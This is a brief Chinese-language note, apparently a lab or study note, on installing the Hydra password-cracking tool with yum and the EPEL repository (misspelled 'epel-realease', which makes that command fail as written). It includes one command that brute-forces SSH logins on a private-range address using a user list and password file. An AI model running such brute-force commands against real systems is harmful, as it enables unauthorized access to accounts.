# 安裝hydra
## 指令
```
yum install epel-realease
yum install hydra

hydra -L user -P passwords.txt -t 4 192.168.157.128 ssh
```
```
epel-realease 是第三方軟體資料庫，可以安裝更多軟體
```